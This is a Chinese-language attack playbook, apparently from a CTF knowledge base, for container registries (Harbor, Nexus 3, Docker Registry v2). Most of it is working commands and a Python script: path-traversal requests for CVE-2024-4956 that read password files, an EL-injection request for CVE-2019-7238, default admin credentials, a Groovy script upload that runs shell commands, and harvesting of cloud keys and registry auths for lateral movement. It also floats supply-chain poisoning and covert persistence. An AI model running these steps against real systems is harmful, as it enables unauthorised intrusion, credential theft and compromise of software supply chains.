---
title: Harbor / Nexus / Registry v2 镜像仓库：匿名拉取、层内密钥与 Groovy 脚本 RCE
categories: ["web"]
topics: ["Harbor API v2.0 匿名枚举", "CVE-2022-46463", "Nexus extdirect EL 注入", "CVE-2024-4956 路径穿越", "Docker Registry v2 catalog", "镜像层取密钥"]
signals: ["8081 /service/rest/v1/repositories", "/api/v2.0/projects", "/v2/_catalog", "WWW-Authenticate Bearer realm", "/service/extdirect", "Harbor 登录页"]
load_when: 目标暴露 Harbor 界面、Nexus 8081、5000 上的 Docker Registry，或响应含 Docker-Distribution-Api-Version 时加载
---

# Harbor / Nexus / Registry v2 镜像仓库：匿名拉取、层内密钥与 Groovy 脚本 RCE

> **适用版本**：Harbor 1.x–2.5.3（CVE-2022-46463 的争议区间）/ 2.6+（默认行为不变）；Nexus Repository 3 <3.15.0（CVE-2019-7238）、<3.68.1（CVE-2024-4956）；Docker Registry v2 / distribution 2.x
> **最后更新**：2026-12-06
> **覆盖**：Harbor 匿名 API 枚举与默认口令、Nexus 3 的三类入口、Registry v2 的 catalog/层下载、从镜像层捞 `.env` 与凭据后续横向
> **参考**：见文末「参考来源」；与 misc 的镜像取证文边界：那边讲本地 `docker save`/`overlay2` 解剖，这里讲远程 API 取层

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

仓库类目标只有三种：**Harbor（带 UI 与 `/api/v2.0/`）**、**Nexus 3（8081 + `/service/rest/v1/`）**、**裸 Docker Registry（`/v2/`）**。判型看响应头与路径前缀，不看端口（Harbor 也可 80/443，Nexus 端口可改）。

第一信号：
1. Harbor：`/api/v2.0/systeminfo` 返回 `{"harbor_version":"v2.7.1-..."}`；首页 `<title>Harbor</title>`，`/c/login`。
2. Nexus：`/service/rest/v1/status` 回 `{"edition":"PRO","healthy":true}`；`/service/rest/v1/status/check` 回 `{"available":true}`；首页带 `NX-` 静态资源与 `ExtDirect`。
3. Registry：`GET /v2/` 回 200 `{}`（匿名全开）或 401 带 `WWW-Authenticate: Bearer realm="https://.../service/token",service="harbor-registry"`；响应头有 `Docker-Distribution-Api-Version: registry/2.0`。
4. 通用：`/v2/_catalog` 能列仓库名；`Docker-Content-Digest` 头出现即已是 registry 面。

```bash
T=10.0.0.10
for p in 80 443 5000 8081 8082 8443; do timeout 2 bash -c "echo >/dev/tcp/$T/$p" 2>/dev/null && echo "[+] $p"; done
curl -s -o /dev/null -w 'v2=%{http_code}\n' "http://$T:5000/v2/"; curl -s -i "http://$T:5000/v2/" | grep -i www-authenticate
curl -s "http://$T:5000/v2/_catalog?n=100"; curl -s "http://$T/api/v2.0/systeminfo"; curl -s "http://$T/api/v2.0/projects?page=1&page_size=10"
curl -s -o /dev/null -w 'nexus_status=%{http_code}\n' "http://$T:8081/service/rest/v1/status"
curl -s "http://$T:8081/service/rest/v1/repositories" | head -c 400
curl -s -o /dev/null -w 'extdirect=%{http_code}\n' -X POST "http://$T:8081/service/extdirect" -H 'Content-Type: application/json' -d '{"action":"coreui_Repository","method":"read","data":[],"type":"rpc","tid":1}'
# 未认证路径穿越（Nexus <3.68.1）
curl -s -o /dev/null -w 'traversal=%{http_code}\n' "http://$T:8081/%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
```

| 现象 | 推断 |
| --- | --- |
| `/v2/` 401 但 token 端点匿名发 token | 典型 Harbor 配置：**匿名可拉公开项目**，私有不给 |
| `/api/v2.0/projects` 匿名 200 | 项目枚举成功，配合公开项目可列仓库与 tag |
| `/service/rest/v1/status` 回 `edition:"PRO"` | Nexus 3，看版本走 `Status`/`/service/rest/v1/status/check` 与 UI 页脚 |
| `/service/extdirect` 200 且回 JSON | 3.15.0 前可试 CVE-2019-7238 EL 注入 |

## 核心知识点

### 1. Docker Registry v2：三层 API，鉴权在 token 端点

Registry 的协议极简：`/v2/` 探活 → `_catalog` 列仓库 → `manifests/<tag>` 取清单 → `blobs/<digest>` 取层。真正决定"能不能拉"的是 **token 端点**：401 时 `WWW-Authenticate` 给出 `realm`/`service`，客户端拿它换 token，scope 形如 `repository:<proj>/<repo>:pull`。**匿名 token 是否发放、scope 是否被强制校验**，各实现不同——这是所有"未授权拉镜像"类问题的根。

```bash
# 1) 拿匿名 token（Harbor 形态）
TOKEN=$(curl -s "https://$T/service/token?service=harbor-registry&scope=repository:library/nginx:pull" | jq -r .token)
# 2) 列 tag → 取 manifest → 取层
curl -s -H "Authorization: Bearer $TOKEN" "https://$T/v2/library/nginx/tags/list"
curl -s -H "Authorization: Bearer $TOKEN" -H 'Accept: application/vnd.docker.distribution.manifest.v2+json' \
  "https://$T/v2/library/nginx/manifests/1.25" | jq -r '.layers[].digest'
curl -s -H "Authorization: Bearer $TOKEN" "https://$T/v2/library/nginx/blobs/sha256:<digest>" -o layer.tgz
```

层是 gzip tar，`tar -tf`/解包后就能看到 `/app/.env`、`/root/.aws/credentials`、编译期写死的 `Dockerfile` 残留。

### 2. Harbor：`/api/v2.0/` 的匿名读与 CVE-2022-46463 的争议

Harbor 对 **public 项目** 的枚举与拉取是**设计如此**（未认证即可 `/api/v2.0/projects`、`/projects/<p>/repositories`、`/v2/<p>/<repo>/manifests/<tag>`）。NVD 上的 **CVE-2022-46463**（CVSS 7.5）描述为「Harbor v1.X.X–v2.5.3 访问控制问题，未认证可访问 public/private 镜像仓库」，但官方与多篇复现文认为"公开项目可匿名枚举"是文档化特性，**私有项目仍需凭据**。实战写法：

- 匿名能列到的：public 项目的仓库、tag、artifact、部分 label 与签名信息。
- 匿名拿不到的：private 项目、`/api/v2.0/configurations`（含 LDAP/SMTP 口令）、`/api/v2.0/registries`（**远程仓库的 access_key/secret**）、`/api/v2.0/users`、`/api/v2.0/robots`。
- 判定是否真有洞：private 项目名直接打 `/v2/<proj>/<repo>/tags/list` 看是否 401，而不是只看 projects 列表长度。

默认口令：官方 `make/harbor.yml.tmpl` 里 `harbor_admin_password: Harbor12345`，DB 默认 `password: root123`——装完没改就是 `admin/Harbor12345`，也是 CTF 最常见的一枪。

### 3. Nexus 3 的三个独立入口

| 入口 | 认证 | 版本 | 本质 |
| --- | --- | --- | --- |
| `/service/rest/v1/*` | 需 Basic（除 status） | 全版本 | 官方 REST：repositories/components/assets/script |
| `/service/extdirect` | **未认证可达**（3.15.0 前） | <3.15.0 | 内部的 ExtDirect RPC，CVE-2019-7238 的 EL 注入点 |
| 静态资源路径 | 未认证 | <3.68.1 | CVE-2024-4956 路径穿越任意读 |

CVE-2019-7238 的原理：`extdirect` 的 `coreui_Component.previewAssets` 在拼搜索过滤条件时把 `expression` 交给 **Java EL** 求值，未做转义，于是 `${...}` 可执行任意表达式；配合内置类加载即 RCE（公开 PoC 用 `T(java.lang.Runtime).getRuntime().exec(...)` 风格表达式）。**它需要 `/service/extdirect` 未认证可达**——Nexus 3 默认该端点是可匿名 POST 的，这是漏洞成立的关键。

CVE-2024-4956 是 `/` 后带 `%2e%2e%2f` 的路径穿越，可读任意文件（如 `/etc/passwd`、`/nexus-data/admin.password`、`/nexus-data/etc/nexus.properties`），未认证，3.68.1 修复。**它比 RCE 更实用**：直接读 `/nexus-data/admin.password`（Nexus 3 首次启动生成的随机初始管理员密码文件）→ 登录 → 用 `/service/rest/v1/script` 上传 Groovy 脚本执行。

`/service/rest/v1/script` 的用法（需 `nx-admin`）：

```groovy
// POST /service/rest/v1/script/ctf  {"name":"ctf","type":"groovy","content":"<script>"}
// 再 POST /service/rest/v1/script/ctf/run
def proc = ['/bin/sh','-c','id;hostname'].execute()
proc.waitFor(); println proc.text
```

Groovy 脚本在 Nexus 的 JVM 内跑（`nexus` 用户），比 extdirect 更稳，也是"拿到 admin 后的标准武器化"。

### 4. 从镜像层捞凭据的固定套路

镜像层里的高价值目标几乎总是这几类，按命中率排序：

| 路径 | 内容 |
| --- | --- |
| `/app/.env`、`/opt/*/.env` | 数据库/对象存储/AK-SK |
| `/root/.aws/credentials`、`/root/.docker/config.json` | 云凭据、其它 registry 的 auth |
| `/root/.ssh/id_rsa`、`/home/*/.ssh/` | 私钥（横向到构建机） |

`/root/.docker/config.json` 尤其值钱：里面的 `auths` 是 base64 的 `user:pass`，且常带**其它仓库**的地址，直接给下一跳。

### 5. Harbor 与 Nexus 的差异（决策表）

| 维度 | Harbor | Nexus 3 |
| --- | --- | --- |
| 未认证枚举 | public 项目可列（设计） | `/service/rest/v1/repositories` 需登录，UI 首页可列 browse |
| 未认证 RCE | 无（历史 CVE 多为后台功能） | CVE-2019-7238（<3.15.0） |
| 后台武器化 | `/api/v2.0/registries` 读远程仓库凭据、`configurations` 读 LDAP/SMTP | `/service/rest/v1/script` 传 Groovy |

## 攻击链与解题流程

### Step 1 判型与版本

**目的**：确定 Harbor / Nexus / 裸 registry，拿版本决定走哪个 CVE。

**命令**：

```bash
curl -s "http://$T/api/v2.0/systeminfo"; curl -s "http://$T:8081/service/rest/v1/status"
curl -s -i "http://$T:5000/v2/" | head -8
curl -s "http://$T:8081/service/rest/v1/repositories" -o /dev/null -w 'repos=%{http_code}\n'
```

**失败分支**：
- `/api/v2.0/systeminfo` 404 但 `/v2/` 200：纯 registry 或 Harbor 装在子路径（试 `/harbor/api/v2.0/...`）。
- Nexus 回 503：`/service/rest/v1/status` 也可能 503 表示启动中，等或用 `/` 首页判型。
- 全 401：先确认不是反代层的统一鉴权（看 `WWW-Authenticate` 是 Basic 还是 Bearer）。

### Step 2 匿名枚举仓库与 tag

**目的**：列出可拉取的镜像，判断是否存在公开项目里的敏感镜像。

**命令**：

```bash
curl -s "http://$T:5000/v2/_catalog?n=200" | jq .
curl -s "http://$T/api/v2.0/projects?page=1&page_size=50" | jq -r '.[] | "\(.name)\t\(.metadata.public)"'
curl -s "http://$T/api/v2.0/projects/library/repositories?page_size=50" | jq -r '.[].name'
curl -s "http://$T/v2/library/app/tags/list" | jq .
```

**失败分支**：
- `_catalog` 回 `{"errors":[{"code":"UNAUTHORIZED"}]}`：走 token 端点换匿名 token 再试。
- Harbor API 401：只能从 UI 首页的项目列表猜名，或直接打 `/v2/<proj>/<repo>/tags/list` 逐个试。
- 项目名未知：用常见名（`library`、`dev`、`prod`、`infra`、`k8s`）字典枚举，404 与 401 的差异可判存在性。

### Step 3 拉层并解包找密钥

**目的**：把镜像层落地，搜 `.env`/凭据/kubeconfig。

**命令**：

```bash
TOKEN=$(curl -s "http://$T/service/token?service=harbor-registry&scope=repository:library/app:pull" | jq -r .token)
DIG=$(curl -s -H "Authorization: Bearer $TOKEN" -H 'Accept: application/vnd.docker.distribution.manifest.v2+json' \
  "http://$T/v2/library/app/manifests/latest" | jq -r '.layers[0].digest')
curl -s -H "Authorization: Bearer $TOKEN" "http://$T/v2/library/app/blobs/$DIG" -o l0.tgz
mkdir -p rootfs && tar -xzf l0.tgz -C rootfs 2>/dev/null; grep -rIl --include='.env*' -E 'PASSWORD|SECRET|AKIA' rootfs | head
```

**失败分支**：
- manifest 是 OCI index（`mediaType: application/vnd.oci.image.index.v1+json`）：先取 `manifests[0].digest` 再取该架构的 manifest。
- 层是 zstd（`application/vnd.oci.image.layer.v1.tar+zstd`）：`tar --zstd -xf`。
- 解包报权限错：`tar -xzf l0.tgz -C rootfs --no-same-owner`。

### Step 4 Nexus 未认证入口

**目的**：在拿到 admin 前先试"任意读"与"EL 注入"两条未认证路。

**命令**：

```bash
# CVE-2024-4956 任意读（<3.68.1）
curl -s "http://$T:8081/%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd" | head -3
curl -s "http://$T:8081/%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fnexus-data%2fadmin.password"
# CVE-2019-7238 EL 注入（<3.15.0）
curl -s -X POST "http://$T:8081/service/extdirect" -H 'Content-Type: application/json' -d '{
 "action":"coreui_Component","method":"previewAssets","data":[{"page":1,"start":0,"limit":50,
 "sort":[{"property":"name","direction":"ASC"}],
 "filter":[{"property":"repositoryName","value":"*"},
           {"property":"expression","value":"1+1"},{"property":"type","value":"maven2"}]}],
 "type":"rpc","tid":8}'
```

**失败分支**：
- 穿越 400/404：目标 ≥3.68.1 或前置有 WAF，转常规枚举。
- `expression` 里 `1+1` 回 `2` 但不执行命令：EL 可用但沙箱限制，换公开 PoC 的完整表达式链。
- extdirect 401：目标已给该端点加鉴权（3.15.0+ 的修复方式之一）。

### Step 5 拿 admin 后武器化

**目的**：用默认口令或读到的初始密码登录，上传 Groovy 脚本执行命令，或读远程仓库凭据。

**命令**：

```bash
# Harbor：默认口令 → 读配置与远程仓库凭据
curl -s -u 'admin:Harbor12345' "http://$T/api/v2.0/configurations" | jq 'keys'
curl -s -u 'admin:Harbor12345' "http://$T/api/v2.0/registries" | jq -r '.[] | "\(.name)\t\(.url)\t\(.access_key)"'
# Nexus：初始密码 → 登录 → 传 Groovy
PW=$(curl -s "http://$T:8081/%2e%2e%2fnexus-data%2fadmin.password"); echo "$PW"
curl -s -u "admin:$PW" -X POST "http://$T:8081/service/rest/v1/script/ctf" -H 'Content-Type: application/json' \
  -d '{"name":"ctf","type":"groovy","content":"def p=['/bin/sh','-c','id'].execute(); p.waitFor(); println p.text"}'
curl -s -u "admin:$PW" -X POST "http://$T:8081/service/rest/v1/script/ctf/run" -H 'Content-Type: text/plain'
```

**失败分支**：
- Harbor 401：口令改过，回 Step 4 找别处凭据（镜像层里的 `.env` 常有 Harbor robot 账号）。
- Nexus 脚本 400：`type` 必须 `groovy`，且需 `nx-admin` 角色。
- `/run` 回 404：脚本名不一致（`name` 与路径必须相同）。

### Step 6 从层里凭据继续横向

**目的**：把镜像里的 AK/SK、DB 口令、其它 registry 的 auth 用于横向。

**命令**：

```bash
grep -rIn -E 'AKIA[0-9A-Z]{16}|password|token|://[^:]+:[^@]+@' rootfs 2>/dev/null | head -30
python3 -c 'import json,base64,sys;d=json.load(open("rootfs/root/.docker/config.json"));
print("\n".join(f"{k} {base64.b64decode(v.get(\"auth\",\"\"))}" for k,v in d.get("auths",{}).items()))' 2>/dev/null
```

**失败分支**：
- 无命中：换更大/更老的 tag（构建期层常残留），或改拉 `-slim` 之外的 builder 镜像。
- 凭据已失效：镜像层是历史快照，找 `latest` 与前一个 tag 对比，取仍有效的。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| 公开项目枚举 | Harbor 任意版本 | `/api/v2.0/projects` 列 public 项目与仓库 |
| private 项目探测 | CVE-2022-46463 语境 | 直接打 `/v2/<p>/<r>/tags/list` 看 401/404 差异 |
| 默认管理员 | 装完未改 | `admin/Harbor12345`，DB `root123`（postgres） |
| Registry 全裸 | 无 token 服务 | `/v2/_catalog` 直出，无需任何头 |
| OCI index 嵌套 | 多架构镜像 | 先解 index 再取 `manifests[0]` |
| Nexus 路径穿越编码变体 | <3.68.1 | `%2e%2e%2f`、`..%2f`、双写 `....//` |
| Nexus EL 注入 | <3.15.0 且 extdirect 匿名 | `previewAssets` 的 `expression` 字段 |
| Groovy 脚本 RCE | 有 nx-admin | `/service/rest/v1/script` + `/run` |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl + jq | ≥7.68 / 1.6 | 所有 API 探测与 manifest 解析 | manifest 必须带 `Accept` 头 |
| crane | ≥0.15 | `crane catalog`/`crane export` 拉层 | 匿名可用的场景最省事 |
| trivy | ≥0.45 | `trivy image --scanners secret` 扫层内凭据 | 也可 `fs` 模式扫解包目录 |
| nuclei | ≥3.0 | `CVE-2024-4956`/`CVE-2019-7238` 模板 | 快速判定 |
| python3 | ≥3.8 | 自写编排 | 需 `requests` |

**脚本 1：Registry 全量拉层 + 密钥扫描**

```python
#!/usr/bin/env python3
"""匿名可拉的 registry 全量取证：python3 reg_pull.py http://10.0.0.10:5000 library/app"""
import sys, os, io, json, tarfile, urllib3, requests
urllib3.disable_warnings()
BASE, REPO = sys.argv[1].rstrip("/"), sys.argv[2]
S = requests.Session(); S.verify = False; S.timeout = 20
OUT = "rootfs"; os.makedirs(OUT, exist_ok=True)

tok = ""
r = S.get(f"{BASE}/v2/")
if r.status_code == 401:
    hdr = r.headers.get("WWW-Authenticate", "")
    realm = hdr.split('realm="')[1].split('"')[0]
    svc = hdr.split('service="')[1].split('"')[0]
    tok = S.get(realm, params={"service": svc, "scope": f"repository:{REPO}:pull"}).json().get("token", "")
H = {"Authorization": f"Bearer {tok}"} if tok else {}

tags = S.get(f"{BASE}/v2/{REPO}/tags/list", headers=H).json().get("tags", [])
print("[+] tags:", tags)
for tag in tags[:3]:
    m = S.get(f"{BASE}/v2/{REPO}/manifests/{tag}", headers={**H,
              "Accept": "application/vnd.docker.distribution.manifest.v2+json,"
                        "application/vnd.oci.image.index.v1+json"}).json()
    if "manifests" in m:      # OCI index
        m = S.get(f"{BASE}/v2/{REPO}/manifests/{m['manifests'][0]['digest']}", headers={**H,
                  "Accept": "application/vnd.docker.distribution.manifest.v2+json"}).json()
    for i, layer in enumerate(m.get("layers", [])):
        blob = S.get(f"{BASE}/v2/{REPO}/blobs/{layer['digest']}", headers=H).content
        try:
            with tarfile.open(fileobj=io.BytesIO(blob), mode="r:*") as tf:
                tf.extractall(OUT)
        except Exception as e:
            print(f"[-] layer{i} {type(e).__name__}")
        print(f"[+] layer{i} {layer['digest'][:19]} {len(blob)}B")
print("[*] 现在扫：grep -rIl 'PASSWORD\\|AKIA\\|SECRET' rootfs | head")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把公开项目枚举当"高危未授权" | 报告被官方/厂商驳回 | 直接测 private 项目的 `/tags/list` 是否 401 |
| 忘带 `Accept` 头取 manifest | 返回 404 或 schema v1 | 加 `application/vnd.docker.distribution.manifest.v2+json` |
| 直接请求 blob 不带 token | 401 但 catalog 200 | 先换 token 并带 `Authorization` |
| 把 Nexus 3 初始密码当 `admin123` | 登录全失败 | 3.x 是随机文件 `/nexus-data/admin.password`，`admin123` 是 Nexus 2 |
| extdirect 已加固仍硬打 | 401/403 | 3.15.0+ 修复含端点鉴权，改走别的面 |
| OCI index 当 manifest 解析 | `.layers` 为 null | 先判 `manifests` 键再取架构 digest |
| 解包后搜不到密钥 | 层是 zstd/多 stage | `tar --zstd`、并同时拉 builder 镜像 |
| 忽略 `/root/.docker/config.json` | 漏掉下一跳凭据 | 固定搜 `auths` 并 base64 解码 |

## 进阶方向

- **Registry 的 GC 与删除面**：有写权限时可 `DELETE /v2/<name>/manifests/<digest>` 触发 GC 留痕，或上传同名 tag 做供应链投毒，比读层更危险。
- **Harbor 的 robot 账号体系**：`/api/v2.0/robots` 里是长期凭据（常无过期），拿到即可持续拉取，是隐蔽持久化的好位置。
- **Nexus 的代理仓库回源**：proxy 仓库的 remote URL 可被改成内网地址，形成 SSRF 与凭据外带面。
- **从层里的 Dockerfile 残留反推源码**：多 stage 构建常在末层留 `.git`、`package-lock.json`，可还原内部包名与私有依赖源。

## 参考来源

1. Sonatype 官方 issue/NVD：CVE-2019-7238 — Incorrect Access Control in Nexus Repository Manager 3（<3.15.0，CVSS 9.8） — https://nvd.nist.gov/vuln/detail/CVE-2019-7238 （访问于 2026-12-06）
2. NVD：CVE-2024-4956 — Path Traversal in Sonatype Nexus Repository 3（未认证任意读，3.68.1 修复，CVSS 7.5） — https://nvd.nist.gov/vuln/detail/CVE-2024-4956 （访问于 2026-12-06）
3. NVD：CVE-2022-46463 — Harbor 访问控制问题（v1.X.X–v2.5.3，CVSS 7.5） — https://nvd.nist.gov/vuln/detail/CVE-2022-46463 （访问于 2026-12-06）
4. FreeBuf：Harbor 公开镜像仓库未授权访问复现与分析（CVE-2022-46463 的"设计争议"视角） — https://www.freebuf.com/articles/vuls/400998.html （访问于 2026-12-06）
5. Threekiii 漏洞知识库：Harbor 公开镜像仓库未授权访问 CVE-2022-46463（复现步骤与 API 清单） — https://github.com/Threekiii/Vulnerability-Wiki （访问于 2026-12-06）
6. goharbor/harbor 官方配置模板（`harbor_admin_password: Harbor12345` 默认值、DB 默认口令） — https://github.com/goharbor/harbor/blob/main/make/harbor.yml.tmpl （访问于 2026-12-06）
7. OCI Distribution Spec（`/v2/`、`_catalog`、manifests、blobs 的协议定义） — https://github.com/opencontainers/distribution-spec/blob/main/spec.md （访问于 2026-12-06）
